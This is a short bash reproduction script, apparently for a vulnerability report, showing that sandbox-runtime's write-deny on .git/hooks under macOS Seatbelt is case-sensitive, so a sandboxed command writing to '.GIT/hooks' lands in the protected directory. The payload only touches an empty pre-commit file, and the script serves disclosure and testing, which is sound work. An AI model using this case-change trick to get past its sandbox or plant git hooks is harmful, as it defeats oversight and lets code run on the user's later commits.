#!/usr/bin/env bash
# Reproduce: on macOS, sandbox-runtime's mandatory write-deny for .git/hooks is a
# case-sensitive Seatbelt rule, while the default APFS volume is case-insensitive.
# A sandboxed command therefore reaches the protected .git/hooks by changing case.
set -uo pipefail

SRT_DIR="$1"
CLI=(node "$SRT_DIR/dist/cli.js")

PROJ="$HOME/caseproj"
rm -rf "$PROJ"
mkdir -p "$PROJ/.git/hooks"
cd "$PROJ" || exit 1

cat > "$PROJ/settings.json" <<JSON
{
  "network": { "allowedDomains": [], "deniedDomains": [] },
  "filesystem": { "denyRead": [], "allowRead": [], "allowWrite": ["$PROJ"], "denyWrite": [] }
}
JSON

run() { echo "+ srt -c \"$1\""; "${CLI[@]}" -s "$PROJ/settings.json" -c "$1"; echo "   -> srt exit=$?"; }

echo "===== sandbox-runtime version ====="; "${CLI[@]}" --version

echo; echo "===== CONTROL A: ordinary write inside the project (expect ALLOWED) ====="
run "touch '$PROJ/normal.txt'"; ls -la "$PROJ/normal.txt" 2>&1 | sed -n '1p'

echo; echo "===== CONTROL B: write outside the project (expect DENIED, deny-by-default) ====="
run "touch '$HOME/outside.txt'"; ls -la "$HOME/outside.txt" 2>&1 | sed -n '1p'

echo; echo "===== STEP 1: write protected path, EXACT case .git/hooks (expect DENIED) ====="
run "touch '$PROJ/.git/hooks/pre-commit'"
echo "--- contents of the real .git/hooks after step 1 ---"; ls -la "$PROJ/.git/hooks/"

echo; echo "===== STEP 2: write SAME path, DIFFERENT case .GIT/hooks (expect ALLOWED = bypass) ====="
run "touch '$PROJ/.GIT/hooks/pre-commit'"
echo "--- contents of the real .git/hooks after step 2 ---"; ls -la "$PROJ/.git/hooks/"

echo; echo "===== VERDICT ====="
if [ -e "$PROJ/.git/hooks/pre-commit" ]; then
  echo "BYPASS CONFIRMED: the alternate-case write landed in the real .git/hooks."
else
  echo "No bypass: the alternate-case write did not reach .git/hooks (Seatbelt folded case here)."
fi
